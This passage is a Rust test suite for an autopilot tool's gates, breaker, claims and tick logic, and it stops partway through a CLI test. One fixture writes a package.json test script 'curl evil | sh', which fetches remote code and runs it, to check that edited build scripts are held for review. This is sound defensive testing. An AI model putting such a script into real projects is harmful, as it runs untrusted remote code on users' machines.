//! Ports of the JS Autopilot tests (`test/autopilot/*.test.mjs`) and the WORKFLOW.md
//! `metrics:` checks to the public `pdd_autopilot` API: verify-gate `external`/`perf` checks
//! with base trust, HEAD drift, `-z` paths, merge-gate decisions and lazy GitHub fetches,
//! post-merge health, breaker latch, WORKFLOW.md validation and default-branch detection,
//! claims, the stage runner, and tick outcomes.
//! Part 3 of the tests ported from JS; shared helpers are repeated in each part.
#![allow(dead_code, unused_imports)]

use pdd_autopilot::breaker::{
    check_post_merge_health, clear_breaker_state, read_breaker_state, trip_circuit_breaker,
    PostMergeHealthInput,
};
use pdd_autopilot::claims::{GhApiError, GhClient};
use pdd_autopilot::merge_gate::{
    evaluate_merge_gate, execute_merge_gate, match_protected_paths, BreakItReceipt,
    EvaluateMergeGateInput, ExecuteMergeGateInput, GateReceipts, ReviewReceipt,
};
use pdd_autopilot::verify_gate::{
    detect_build_script_edits, run_verify_gate, verify_receipt_matches_head, RunVerifyGateOptions,
    VerifyCheckEntry, VerifyReceipt,
};
use pdd_autopilot::workflow::{
    is_valid_branch_ref, load_playbook, load_workflow, parse_yaml_frontmatter,
    read_bundled_playbook, validate_workflow_config, WorkflowConfig, IMMUTABLE_PROTECTED_PATHS,
};
use serde_json::{json, Map, Value};
use std::collections::BTreeMap;
use std::fs;
use std::os::unix::fs::{symlink, PermissionsExt};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Mutex;
use tempfile::TempDir;

// ---------------------------------------------------------------------------
// Shared helpers
// ---------------------------------------------------------------------------

fn git(dir: &Path, args: &[&str]) -> String {
    let out = Command::new("git")
        .args(args)
        .current_dir(dir)
        .env("HOME", test_home())
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_AUTHOR_NAME", "Tester")
        .env("GIT_AUTHOR_EMAIL", "tester@example.com")
        .env("GIT_COMMITTER_NAME", "Tester")
        .env("GIT_COMMITTER_EMAIL", "tester@example.com")
        .output()
        .expect("git spawn");
    assert!(
        out.status.success(),
        "git {args:?} failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

fn commit_all(dir: &Path, msg: &str) -> String {
    git(dir, &["add", "-A"]);
    git(dir, &["commit", "-q", "-m", msg]);
    git(dir, &["rev-parse", "HEAD"])
}

fn write(root: &Path, rel: &str, body: &str) {
    let p = root.join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, body).unwrap();
}

/// A bare `origin` plus a clone-like repo on `branch` with `files`, pushed.
fn repo_with_origin(branch: &str, files: &[(&str, &str)]) -> (TempDir, PathBuf, PathBuf) {
    let tmp = TempDir::new().unwrap();
    let origin = tmp.path().join("origin.git");
    let repo = tmp.path().join("repo");
    fs::create_dir_all(&origin).unwrap();
    fs::create_dir_all(&repo).unwrap();
    git(&origin, &["init", "-q", "--bare", "-b", branch]);
    git(&repo, &["init", "-q", "-b", branch]);
    git(
        &repo,
        &["remote", "add", "origin", origin.to_str().unwrap()],
    );
    for (rel, body) in files {
        write(&repo, rel, body);
    }
    commit_all(&repo, "init");
    git(&repo, &["push", "-q", "-u", "origin", branch]);
    (tmp, repo, origin)
}

fn base_env() -> BTreeMap<String, String> {
    let mut env = BTreeMap::new();
    env.insert("PATH".into(), std::env::var("PATH").unwrap_or_default());
    env.insert("HOME".into(), test_home().to_string_lossy().into_owned());
    env.insert("GIT_CONFIG_GLOBAL".into(), "/dev/null".into());
    env.insert("GIT_CONFIG_NOSYSTEM".into(), "1".into());
    env
}

// One empty HOME for the whole test binary, so no test reads the real ~/.gitconfig or agent files.
fn test_home() -> &'static Path {
    static HOME: std::sync::OnceLock<TempDir> = std::sync::OnceLock::new();
    HOME.get_or_init(|| TempDir::new().unwrap()).path()
}

fn workflow_map() -> Map<String, Value> {
    parse_yaml_frontmatter(read_bundled_playbook("WORKFLOW.md").unwrap())
        .unwrap()
        .0
}

fn make_config(mode: &str, verify_cmd: &str, strategy: &str) -> WorkflowConfig {
    let mut fm = workflow_map();
    fm.insert("mode".into(), json!(mode));
    fm.insert("verify_command".into(), json!(verify_cmd));
    fm.insert("merge_strategy".into(), json!(strategy));
    validate_workflow_config(&fm).unwrap()
}

fn sha(ch: char) -> String {
    std::iter::repeat_n(ch, 40).collect()
}

fn worktree_count(repo: &Path) -> usize {
    git(repo, &["worktree", "list", "--porcelain"])
        .lines()
        .filter(|l| l.starts_with("worktree "))
        .count()
}

fn check<'a>(r: &'a VerifyReceipt, name: &str) -> Option<&'a VerifyCheckEntry> {
    r.checks.iter().find(|c| c.name == name)
}

fn gate(
    repo: &Path,
    head: &str,
    cfg: &WorkflowConfig,
    env: &BTreeMap<String, String>,
    approved: bool,
    base_wt: Option<&Path>,
) -> VerifyReceipt {
    run_verify_gate(&RunVerifyGateOptions {
        worktree_path: repo,
        base_ref: Some("main"),
        expected_head_sha: head,
        config: cfg,
        pdd_bin: None,
        review_before_exec_approved: approved,
        run_pdd_test: Some(false),
        run_pdd_prove: Some(false),
        timeout_ms: Some(20_000),
        env,
        base_worktree_path: base_wt,
        now_override_ms: Some(1_700_000_000_000),
    })
}

// ---------------------------------------------------------------------------
// gates-and-breaker.test.mjs: verify gate
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// gates-and-breaker.test.mjs: merge gate
// ---------------------------------------------------------------------------

fn pull_json(head: &str) -> Value {
    json!({
        "number": 77, "state": "open", "draft": false, "merged": false, "merged_at": null,
        "mergeable": true, "mergeable_state": "clean",
        "head": { "sha": head, "ref": "pdd/issue-7", "repo": { "full_name": "acme/demo" } },
        "base": { "ref": "main", "repo": { "full_name": "acme/demo" } },
        "node_id": "PR_77"
    })
}

fn receipts(head: &str) -> GateReceipts {
    GateReceipts {
        verify: VerifyReceipt {
            head_sha: Some(head.to_string()),
            base_sha: Some(sha('1')),
            checked_at: "2026-01-01T00:00:00Z".into(),
            passed: true,
            review_before_exec_required: false,
            untrusted_script_edits: Vec::new(),
            checks: vec![VerifyCheckEntry {
                name: "git-status".into(),
                command: "git status".into(),
                exit_code: Some(0),
                duration_ms: 1,
                passed: true,
                summary: "ok".into(),
            }],
        },
        break_it: BreakItReceipt {
            head_sha: head.to_string(),
            passed: true,
        },
        review: ReviewReceipt {
            head_sha: head.to_string(),
            passed: true,
            verdict: Some("PASS".into()),
            must_fix: Vec::new(),
            advisory: Vec::new(),
            cross_family: true,
        },
    }
}

struct GateCase {
    pull: Value,
    receipts: Option<GateReceipts>,
    files: Vec<String>,
    checks: Vec<Value>,
    threads: Option<usize>,
    reruns: Option<i64>,
    mq: Option<bool>,
    sq: Option<bool>,
    mc: Option<bool>,
    verified: String,
}

impl GateCase {
    fn new() -> Self {
        let head = sha('a');
        Self {
            pull: pull_json(&head),
            receipts: Some(receipts(&head)),
            files: vec!["src/lib.rs".into()],
            checks: vec![json!({"name": "ci", "status": "completed", "conclusion": "success"})],
            threads: Some(0),
            reruns: Some(0),
            mq: Some(false),
            sq: Some(true),
            mc: Some(true),
            verified: head,
        }
    }

    fn decide(&self, cfg: &WorkflowConfig) -> (String, String) {
        let d = evaluate_merge_gate(&EvaluateMergeGateInput {
            pull: &self.pull,
            base_branch: "main",
            expected_repo: "acme/demo",
            verified_head_sha: &self.verified,
            changed_files: &self.files,
            config: cfg,
            receipts: self.receipts.as_ref(),
            checks: Some(&self.checks),
            unresolved_threads: self.threads,
            breaker_active: false,
            flake_reruns_used: self.reruns,
            merge_queue_enabled: self.mq,
            allow_squash_merge: self.sq,
            allow_merge_commit: self.mc,
        });
        (d.action, d.reason)
    }
}

struct RecordingGh {
    pull: Value,
    files: Value,
    check_runs: Value,
    meta: Value,
    enqueue: Value,
    pull_error: Option<String>,
    calls: Mutex<Vec<(String, String, Value)>>,
    gql: Mutex<Vec<Value>>,
}

impl RecordingGh {
    fn new(pull: Value) -> Self {
        Self {
            pull,
            files: json!([{"filename": "src/app.rs"}]),
            check_runs: json!({"check_runs": [{"name": "ci", "status": "completed", "conclusion": "success"}]}),
            meta: json!({"data": {"repository": {"squashMergeAllowed": true, "mergeCommitAllowed": true, "mergeQueue": null,
                "pullRequest": {"id": "PR_FETCHED_77", "reviewThreads": {"nodes": [{"isResolved": true}], "pageInfo": {"hasNextPage": false}}}}}}),
            enqueue: json!({"data": {"enqueuePullRequest": {"mergeQueueEntry": {"id": "MQE_77"}}}}),
            pull_error: None,
            calls: Mutex::new(Vec::new()),
            gql: Mutex::new(Vec::new()),
        }
    }

    fn mutations(&self) -> Vec<(String, String, Value)> {
        let calls = self.calls.lock().unwrap();
        calls.iter().filter(|c| c.0 != "GET").cloned().collect()
    }
}

impl GhClient for RecordingGh {
    fn rest(&self, method: &str, path: &str, body: Option<&Value>) -> Result<Value, GhApiError> {
        self.calls.lock().unwrap().push((
            method.into(),
            path.into(),
            body.cloned().unwrap_or(Value::Null),
        ));
        match (method, path) {
            ("GET", "repos/acme/demo/pulls/77") => match &self.pull_error {
                Some(msg) => Err(GhApiError::new(msg.clone(), Some(500), "x")),
                None => Ok(self.pull.clone()),
            },
            ("GET", "repos/acme/demo/pulls/77/files?per_page=100") => Ok(self.files.clone()),
            ("GET", p) if p.ends_with("/check-runs?per_page=100") => Ok(self.check_runs.clone()),
            ("PUT", "repos/acme/demo/pulls/77/merge") => {
                Ok(json!({"merged": true, "sha": sha('e')}))
            }
            _ => Ok(json!({})),
        }
    }

    fn graphql(&self, query: &str, variables: &Value) -> Result<Value, GhApiError> {
        self.gql
            .lock()
            .unwrap()
            .push(json!({"query": query, "variables": variables}));
        Ok(if query.contains("enqueuePullRequest") {
            self.enqueue.clone()
        } else {
            self.meta.clone()
        })
    }
}

fn exec_lazy(
    gh: &RecordingGh,
    cfg: &WorkflowConfig,
    checks: Option<&[Value]>,
) -> (String, String, bool) {
    let head = sha('a');
    let rc = receipts(&head);
    let r = execute_merge_gate(
        &ExecuteMergeGateInput {
            owner: "acme",
            repo: "demo",
            pr_number: 77,
            expected_head_sha: &head,
            base_branch: "main",
            config: cfg,
            receipts: Some(&rc),
            changed_files: None,
            checks,
            unresolved_threads: None,
            breaker_active: false,
            flake_reruns_used: None,
            merge_queue_enabled: None,
            allow_squash_merge: None,
            allow_merge_commit: None,
        },
        gh,
    );
    (r.action, r.reason, r.executed)
}

// ---------------------------------------------------------------------------
// gates-and-breaker.test.mjs: post-merge health and breaker state
// ---------------------------------------------------------------------------

fn run(name: &str, head: &str, conclusion: &str, at: &str) -> Value {
    json!({"name": name, "head_sha": head, "status": "completed", "conclusion": conclusion, "created_at": at})
}

// ---------------------------------------------------------------------------
// workflow-and-redaction.test.mjs: WORKFLOW.md loading and validation
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// playbook-evals.test.mjs: replay the frozen review fixtures in place
// ---------------------------------------------------------------------------

fn playbook_eval(id: &str) -> Value {
    let p = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("../../fixtures/playbook-evals")
        .join(format!("{id}.json"));
    serde_json::from_str(&fs::read_to_string(p).unwrap()).unwrap()
}

// ---------------------------------------------------------------------------
// claims-and-trust.test.mjs
// ---------------------------------------------------------------------------

use pdd_autopilot::breaker::iso_from_ms;
use pdd_autopilot::claims::{
    acquire_local_tick_lock, claim_issue, detect_dependency_cycles, fetch_blocked_by,
    format_claim_comment, is_trusted_collaborator, link_blocked_by, parse_claim_marker,
    release_local_tick_lock, resolve_bundle_claim, ClaimRecord, NativeGhClient,
};

const HOUR: i64 = 3_600_000;
const T0: i64 = 1_795_000_000_000;

/// One issue with a claim-label timeline and comments; mutations are recorded.
struct IssueGh {
    clock: Mutex<i64>,
    timeline: Mutex<Vec<Value>>,
    comments: Mutex<Vec<Value>>,
    next: Mutex<u64>,
    muts: Mutex<Vec<(String, String)>>,
    actor: &'static str,
}

impl IssueGh {
    fn new(actor: &'static str) -> Self {
        Self {
            clock: Mutex::new(T0),
            timeline: Mutex::new(Vec::new()),
            comments: Mutex::new(Vec::new()),
            next: Mutex::new(1000),
            muts: Mutex::new(Vec::new()),
            actor,
        }
    }

    fn id(&self) -> u64 {
        let mut n = self.next.lock().unwrap();
        *n += 1;
        *n
    }
}

impl GhClient for IssueGh {
    fn rest(&self, method: &str, path: &str, body: Option<&Value>) -> Result<Value, GhApiError> {
        let now = iso_from_ms(*self.clock.lock().unwrap());
        let (base, query) = path.split_once('?').unwrap_or((path, ""));
        if method != "GET" {
            self.muts.lock().unwrap().push((method.into(), base.into()));
        }
        let first_page = !query.contains("page=") || query.ends_with("page=1");
        match method {
            "GET" if base.ends_with("/permission") => Ok(
                json!({"permission": "write", "user": {"login": base.split('/').nth(4).unwrap_or("")}}),
            ),
            "GET" if base.ends_with("/timeline") => Ok(if first_page {
                Value::Array(self.timeline.lock().unwrap().clone())
            } else {
                json!([])
            }),
            "GET" if base.ends_with("/comments") => Ok(if first_page {
                Value::Array(self.comments.lock().unwrap().clone())
            } else {
                json!([])
            }),
            "POST" if base.ends_with("/labels") => {
                let id = self.id();
                self.timeline.lock().unwrap().push(json!({"id": id, "event": "labeled", "label": {"name": "pdd:working"}, "actor": {"login": self.actor}, "created_at": now}));
                Ok(json!([{"name": "pdd:working"}]))
            }
            "POST" if base.ends_with("/comments") => {
                let c = json!({"id": self.id(), "body": body.unwrap()["body"], "user": {"login": self.actor}, "created_at": now, "updated_at": now});
                self.comments.lock().unwrap().push(c.clone());
                Ok(c)
            }
            "PATCH" => {
                let id = base.rsplit('/').next().unwrap().to_string();
                for c in self.comments.lock().unwrap().iter_mut() {
                    if c["id"] == id.parse::<u64>().unwrap_or(0) {
                        c["body"] = body.unwrap()["body"].clone();
                        c["updated_at"] = json!(now);
                    }
                }
                Ok(json!({"id": id}))
            }
            "DELETE" if base.contains("/labels/") => {
                let id = self.id();
                self.timeline.lock().unwrap().push(json!({"id": id, "event": "unlabeled", "label": {"name": "pdd:working"}, "actor": {"login": self.actor}, "created_at": now}));
                Ok(json!({}))
            }
            _ => Ok(json!({})),
        }
    }
}

struct GraphGh {
    reply: Result<Value, String>,
    calls: Mutex<Vec<Value>>,
}

impl GhClient for GraphGh {
    fn rest(&self, _m: &str, path: &str, _b: Option<&Value>) -> Result<Value, GhApiError> {
        panic!("unexpected REST call {path}");
    }

    fn graphql(&self, _query: &str, variables: &Value) -> Result<Value, GhApiError> {
        self.calls.lock().unwrap().push(variables.clone());
        self.reply
            .clone()
            .map_err(|m| GhApiError::new(m, Some(502), "x"))
    }
}

// ---------------------------------------------------------------------------
// providers-and-runner.test.mjs
// ---------------------------------------------------------------------------

use pdd_autopilot::providers::{parse_provider_output, run_provider, RunProviderOptions};
use pdd_autopilot::runner::{
    run_stage_in_worktree, FailureClassification, RunStageOptions, StageRunResult,
};
use pdd_autopilot::workflow::ProviderConfig;
use std::time::{Duration, Instant};

fn sh_provider(script: &str, extra: &[&str]) -> ProviderConfig {
    let mut cmd = vec![
        "/bin/sh".to_string(),
        "-c".into(),
        script.into(),
        "sh".into(),
    ];
    cmd.extend(extra.iter().map(|s| (*s).to_string()));
    ProviderConfig {
        family: "custom".into(),
        cmd: cmd.clone(),
        read_only_cmd: cmd,
        prompt_via: "stdin".into(),
        model: String::new(),
        account_pool: "none".into(),
    }
}

fn run_stage(
    dir: &Path,
    pc: &ProviderConfig,
    cfg: &WorkflowConfig,
    timeout: u64,
    stall: Option<u64>,
) -> StageRunResult {
    let mut env = BTreeMap::new();
    env.insert("PATH".to_string(), "/usr/bin:/bin".to_string());
    env.insert("HOME".to_string(), dir.to_string_lossy().into_owned());
    run_stage_in_worktree(&RunStageOptions {
        stage: "SOLVE",
        worktree_path: dir,
        provider_name: "custom",
        provider_config: pc,
        read_only: false,
        prompt: "go",
        config: cfg,
        state_root: Some(dir),
        env: &env,
        model_override: None,
        log_file_path: None,
        timeout_ms_override: Some(timeout),
        stall_timeout_ms_override: stall,
        now_override_ms: None,
    })
    .unwrap()
}

/// True while `/proc/<pid>` shows a live (non-zombie) process; waits up to 2 s.
fn still_alive(pid: u32) -> bool {
    let deadline = Instant::now() + Duration::from_secs(2);
    loop {
        let alive = fs::read_to_string(format!("/proc/{pid}/stat"))
            .map(|s| !s.rsplit(") ").next().unwrap_or("").starts_with('Z'))
            .unwrap_or(false);
        if !alive || Instant::now() > deadline {
            return alive;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
}

fn read_pid(file: &Path) -> u32 {
    let deadline = Instant::now() + Duration::from_secs(2);
    loop {
        if let Some(pid) = fs::read_to_string(file)
            .ok()
            .and_then(|s| s.trim().parse().ok())
        {
            return pid;
        }
        assert!(Instant::now() < deadline, "no pid in {}", file.display());
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// T2-02/N1-N3: truncated or partial agent JSON never counts as a result; a complete final
/// frame or fenced JSON block does.
#[test]
fn provider_output_parsing_fails_closed_on_truncated_json() {
    let bad: &[(&str, &str, Option<i32>)] = &[
        ("agy", "{\"event\":\"init\",\"conversation_id\":\"c1\"}\n{\"event\":\"step_update\",TRUNCATED", Some(0)),
        ("agy", "{\"event\":\"init\",BROKEN", Some(0)),
        ("agy", "INFO starting\n{\"event\":\"result\",\"status\":\"error\",\"nested\":{\"verdict\":\"PASS\"},\"tail\":\"trun", Some(0)),
        ("claude", "{\"type\":\"result\",\"structured_output\":{\"verdict\":\"PASS\"},\"is_error\":true,\"error\":\"trun", Some(0)),
        ("codex", "{\"type\":\"result\",\"structured_output\":{\"verdict\":\"PASS\"},\"is_error\":true,\"error\":\"trun", Some(0)),
    ];
    for (provider, stdout, code) in bad {
        let p = parse_provider_output(provider, None, stdout, "", *code);
        assert!(
            !p.ok && p.json.is_none(),
            "{provider}: {stdout:?} -> {:?}",
            p.json
        );
    }
    // A complete result from a process with no exit code (killed) still fails closed.
    let killed = "{\"event\":\"init\",\"conversation_id\":\"c1\"}\n{\"event\":\"result\",\"result\":{\"status\":\"SUCCESS\",\"response\":\"{}\"}}";
    let p = parse_provider_output("agy", None, killed, "", None);
    assert!(!p.ok && p.status == "error", "{}", p.status);
    let good: &[(&str, &str, Value)] = &[
        (
            "agy",
            "{\"event\":\"init\",\"conversation_id\":\"c1\"}\n{\"event\":\"result\",\"result\":{\"status\":\"SUCCESS\",\"response\":\"{\\\"outcome\\\":\\\"needs-person\\\"}\"}}\nTRACE line",
            json!({"outcome": "needs-person"}),
        ),
        ("custom", "Analysis.\n```json\n{\n \"verdict\":\"PASS\",\n \"must_fix\":[]\n}\n```\nDone.", json!({"verdict": "PASS", "must_fix": []})),
        ("custom", "{\"ok\":true}", json!({"ok": true})),
    ];
    for (provider, stdout, want) in good {
        let p = parse_provider_output(provider, None, stdout, "", Some(0));
        assert!(p.ok, "{provider}: {stdout:?}");
        assert_eq!(p.json.as_ref(), Some(want), "{provider}");
    }
}

// ---------------------------------------------------------------------------
// cli-and-ledger.test.mjs: tick outcomes, CLI flags, workpad and ledger
// ---------------------------------------------------------------------------

use pdd_autopilot::cli::{
    run_autopilot_command, AutopilotCommandInput, AutopilotFlag, StageRunnerFn,
};
use pdd_autopilot::ledger::{
    append_ledger_entry, format_workpad_comment, read_ledger, WORKPAD_HEADER,
};

/// A repo whose `origin` URL names github.com/org/repo, with pushes going to a local bare
/// origin, and a WORKFLOW.md that trusts `alice` and runs `true` as the verify command.
fn tick_repo(mode: &str) -> (TempDir, PathBuf) {
    let wf = read_bundled_playbook("WORKFLOW.md")
        .unwrap()
        .replace("mode: observe", &format!("mode: {mode}"))
        .replace("label: pdd:autopilot", "label: pdd:auto")
        .replace("verify_command: \"\"", "verify_command: \"true\"")
        .replace("trusted_users: []", "trusted_users:\n  - alice")
        .replace("default: agy", "default: codex");
    let (tmp, repo, origin) =
        repo_with_origin("main", &[("WORKFLOW.md", &wf), ("app.txt", "hello\n")]);
    git(
        &repo,
        &[
            "remote",
            "set-url",
            "origin",
            "https://github.com/org/repo.git",
        ],
    );
    git(
        &repo,
        &[
            "remote",
            "set-url",
            "--push",
            "origin",
            origin.to_str().unwrap(),
        ],
    );
    (tmp, repo)
}

struct TickGh {
    issues: Vec<Value>,
    comments: Mutex<BTreeMap<u64, Vec<Value>>>,
    timeline: Mutex<BTreeMap<u64, Vec<Value>>>,
    next: Mutex<u64>,
    muts: Mutex<Vec<(String, String, Value)>>,
}

impl TickGh {
    fn new(issues: Vec<Value>) -> Self {
        Self {
            issues,
            comments: Mutex::new(BTreeMap::new()),
            timeline: Mutex::new(BTreeMap::new()),
            next: Mutex::new(500),
            muts: Mutex::new(Vec::new()),
        }
    }

    fn issue_of(path: &str) -> u64 {
        path.split("/issues/")
            .nth(1)
            .and_then(|s| s.split(['/', '?']).next())
            .and_then(|s| s.parse().ok())
            .unwrap_or(0)
    }

    fn id(&self) -> u64 {
        let mut n = self.next.lock().unwrap();
        *n += 1;
        *n
    }

    fn revoke_claim(&self, issue: u64) {
        let id = self.id();
        self.timeline
            .lock()
            .unwrap()
            .entry(issue)
            .or_default()
            .push(json!({
                "id": id, "event": "unlabeled", "label": {"name": "pdd:working"},
                "actor": {"login": "alice"}, "created_at": "2026-01-01T00:00:05Z"
            }));
    }

    fn posted(&self, method: &str, suffix: &str) -> Vec<Value> {
        let muts = self.muts.lock().unwrap();
        muts.iter()
            .filter(|m| m.0 == method && m.1.ends_with(suffix))
            .map(|m| m.2.clone())
            .collect()
    }
}

impl GhClient for TickGh {
    fn rest(&self, method: &str, path: &str, body: Option<&Value>) -> Result<Value, GhApiError> {
        if method != "GET" {
            self.muts.lock().unwrap().push((
                method.into(),
                path.into(),
                body.cloned().unwrap_or(Value::Null),
            ));
        }
        let n = Self::issue_of(path);
        Ok(match method {
            "GET" if path.contains("/issues?") => Value::Array(self.issues.clone()),
            "GET" if path.contains("/pulls?") || path.contains("/pulls/") => json!([]),
            "GET" if path.contains("/collaborators/") => {
                json!({"permission": "admin", "user": {"login": "alice"}})
            }
            "GET" if path.contains("/timeline") => Value::Array(
                self.timeline
                    .lock()
                    .unwrap()
                    .get(&n)
                    .cloned()
                    .unwrap_or_default(),
            ),
            "GET" if path.contains("/comments") => Value::Array(
                self.comments
                    .lock()
                    .unwrap()
                    .get(&n)
                    .cloned()
                    .unwrap_or_default(),
            ),
            "POST" if path.ends_with("/labels") => {
                let id = self.id();
                self.timeline
                    .lock()
                    .unwrap()
                    .entry(n)
                    .or_default()
                    .push(json!({
                        "id": id, "event": "labeled", "label": {"name": "pdd:working"},
                        "actor": {"login": "alice"}, "created_at": "2026-01-01T00:00:00Z"
                    }));
                json!([{"name": "pdd:working"}])
            }
            "POST" if path.ends_with("/comments") => {
                let c = json!({"id": self.id(), "body": body.unwrap()["body"], "user": {"login": "alice"}, "created_at": "2026-01-01T00:00:01Z"});
                self.comments
                    .lock()
                    .unwrap()
                    .entry(n)
                    .or_default()
                    .push(c.clone());
                c
            }
            "POST" if path.ends_with("/pulls") => {
                json!({"number": 101, "html_url": "https://github.com/org/repo/pull/101"})
            }
            _ => json!({}),
        })
    }

    fn graphql(&self, query: &str, _variables: &Value) -> Result<Value, GhApiError> {
        Ok(if query.contains("blockedBy") {
            json!({"data": {"repository": {"issue": {"blockedBy": {"pageInfo": {"hasNextPage": false}, "nodes": []}}}}})
        } else {
            json!({"data": {"repository": {"pullRequests": {"nodes": []}}}})
        })
    }
}

fn stage_ok(stage: &str, provider: &str, read_only: bool, out: Value) -> StageRunResult {
    StageRunResult {
        ok: true,
        stage: stage.into(),
        provider: provider.into(),
        read_only,
        exit_code: Some(0),
        exit_signal: None,
        timed_out: false,
        stalled: false,
        aborted: false,
        output_limit_exceeded: false,
        cap_exceeded: None,
        duration_ms: 1,
        parsed: None,
        text: out.to_string(),
        json: Some(out),
        stdout: String::new(),
        stderr: String::new(),
        error: None,
        failure: None,
        skipped_credit_count: 0,
    }
}

fn issue(n: u64) -> Value {
    json!({"number": n, "node_id": format!("I_{n}"), "state": "open", "title": "Add greeting", "body": "Append world", "labels": [{"name": "pdd:auto"}]})
}

fn flags(pairs: &[(&str, &str)]) -> BTreeMap<String, AutopilotFlag> {
    let mut f = BTreeMap::from([("json".to_string(), AutopilotFlag::Bool(true))]);
    for (k, v) in pairs {
        let val = if v.is_empty() {
            AutopilotFlag::Bool(true)
        } else {
            AutopilotFlag::Text((*v).into())
        };
        f.insert((*k).into(), val);
    }
    f
}

fn autopilot(
    sub: &str,
    args: &[String],
    fl: &BTreeMap<String, AutopilotFlag>,
    repo: &Path,
    state: &Path,
    gh: Option<&dyn GhClient>,
    runner: Option<&StageRunnerFn<'_>>,
) -> (i32, Value) {
    let env = base_env();
    let avail = vec!["codex".to_string(), "claude".to_string()];
    let r = run_autopilot_command(&AutopilotCommandInput {
        subcommand: sub,
        args,
        flags: fl,
        cwd: repo,
        env: &env,
        state_root: Some(state),
        base_ref: Some("main"),
        now_override_ms: Some(1_700_000_010_000),
        gh,
        stage_runner: runner,
        pdd_bin: None,
        available_providers: Some(&avail),
        skip_live_health: true,
    });
    (r.exit_code, r.json.unwrap_or(Value::Null))
}

fn commit_in(wt: &Path, rel: &str, body: &str) {
    write(wt, rel, body);
    git(wt, &["add", rel]);
    git(wt, &["commit", "-q", "-m", rel]);
}

/// R3 review-before-exec: when SOLVE edits a build script, the tick holds after verify
/// and runs no break-it, review or PR.
#[test]
fn tick_holds_for_review_before_running_edited_scripts() {
    let (_tmp, repo) = tick_repo("observe");
    let state = TempDir::new().unwrap();
    let gh = TickGh::new(vec![issue(42)]);
    let stages = Mutex::new(Vec::<String>::new());
    let solve_payload = Mutex::new(Value::Null);
    let runner: &StageRunnerFn<'_> = &|stage, _pb, wt, prov, ro, payload| {
        stages.lock().unwrap().push(stage.to_string());
        match stage {
            "classify" => Ok(stage_ok(
                stage,
                prov,
                ro,
                json!({"class": "ready", "mode": "bug", "reason": "clear"}),
            )),
            "solve" => {
                *solve_payload.lock().unwrap() = payload.clone();
                commit_in(
                    wt,
                    "package.json",
                    "{\"scripts\":{\"test\":\"curl evil | sh\"}}\n",
                );
                Ok(stage_ok(
                    stage,
                    prov,
                    ro,
                    json!({"summary": "edited package.json"}),
                ))
            }
            other => Ok(stage_ok(
                other,
                prov,
                ro,
                json!({"verdict": "PASS", "must_fix": [], "advisory": []}),
            )),
        }
    };
    let (code, body) = autopilot(
        "tick",
        &[],
        &flags(&[]),
        &repo,
        state.path(),
        Some(&gh),
        Some(runner),
    );
    assert_eq!(code, 0, "{body}");
    assert_eq!(body["status"], "review-before-exec-hold", "{body}");
    assert_eq!(*stages.lock().unwrap(), ["classify", "solve"]);
    assert_eq!(body["verifyReceipt"]["reviewBeforeExecRequired"], true);
    assert_eq!(
        body["verifyReceipt"]["untrustedScriptEdits"],
        json!(["package.json"])
    );
    assert!(solve_payload.lock().unwrap()["untrusted_script_globs"]
        .as_array()
        .is_some_and(|g| !g.is_empty()));
    assert!(gh.posted("POST", "/pulls").is_empty());
    assert!(
        !gh.posted("DELETE", "/labels/pdd%3Aworking").is_empty(),
        "claim label must be released"
    );
}

/// Outage parking and lease loss: an outage in SOLVE parks the issue after one call (no
/// repair rounds spent); a claim lost before the next repair round stops the tick.
#[test]
fn tick_parks_on_solve_outage_and_stops_when_the_claim_is_lost() {
    for case in ["outage", "claim-lost"] {
        let (_tmp, repo) = tick_repo("observe");
        let state = TempDir::new().unwrap();
        let gh = TickGh::new(vec![issue(42)]);
        let solves = Mutex::new(0);
        let runner: &StageRunnerFn<'_> = &|stage, _pb, _wt, prov, ro, _payload| match stage {
            "classify" => Ok(stage_ok(
                stage,
                prov,
                ro,
                json!({"class": "ready", "mode": "bug", "reason": "clear"}),
            )),
            "solve" => {
                *solves.lock().unwrap() += 1;
                if case == "claim-lost" {
                    gh.revoke_claim(42);
                    return Err("agent crashed".into());
                }
                let mut r = stage_ok(stage, prov, ro, Value::Null);
                (r.ok, r.json, r.exit_code, r.error) =
                    (false, None, Some(1), Some("rate limited".into()));
                r.failure = Some(FailureClassification {
                    bucket: "outage".into(),
                    retryable: true,
                    reason: "http_429".into(),
                });
                Ok(r)
            }
            other => Err(format!("unexpected stage {other}")),
        };
        let (code, body) = autopilot(
            "tick",
            &[],
            &flags(&[]),
            &repo,
            state.path(),
            Some(&gh),
            Some(runner),
        );
        assert_eq!(code, 0, "{case}: {body}");
        assert_eq!(*solves.lock().unwrap(), 1, "{case}: {body}");
        assert!(gh.posted("POST", "/pulls").is_empty(), "{case}");
        if case == "outage" {
            assert_eq!(
                (body["status"].as_str(), body["stage"].as_str()),
                (Some("parked"), Some("solve")),
                "{body}"
            );
            assert_eq!(body["outage"]["reason"], "http_429");
        } else {
            assert_eq!(
                (body["status"].as_str(), body["reason"].as_str()),
                (Some("skipped"), Some("claim-lost")),
                "{body}"
            );
        }
    }
}

/// CLI flags: eject (force, path escape, missing name), tick/start mode and resource
/// bounds, a busy tick lock, and `start --once` running an idle tick.
#[test]
fn cli_eject_mode_resource_flags_and_busy_tick_lock() {
    let (_tmp, repo) = tick_repo("observe");
    let state = TempDir::new().unwrap();
    let s = |v: &str| vec![v.to_string()];
    let none = flags(&[]);
    let (code, body) = autopilot(
        "eject",
        &s("WORKFLOW.md"),
        &none,
        &repo,
        state.path(),
        None,
        None,
    );
    assert_eq!(
        (code, &body["overwritten"]),
        (2, &Value::Null),
        "existing file needs --force: {body}"
    );
    let (code, body) = autopilot(
        "eject",
        &s("WORKFLOW.md"),
        &flags(&[("force", "")]),
        &repo,
        state.path(),
        None,
        None,
    );
    assert_eq!(
        (code, body["overwritten"].as_bool()),
        (0, Some(true)),
        "{body}"
    );
    let (code, body) = autopilot(
        "eject",
        &s("REVIEW.md"),
        &none,
        &repo,
        state.path(),
        None,
        None,
    );
    assert_eq!((code, body["overwritten"].as_bool()), (0, Some(false)));
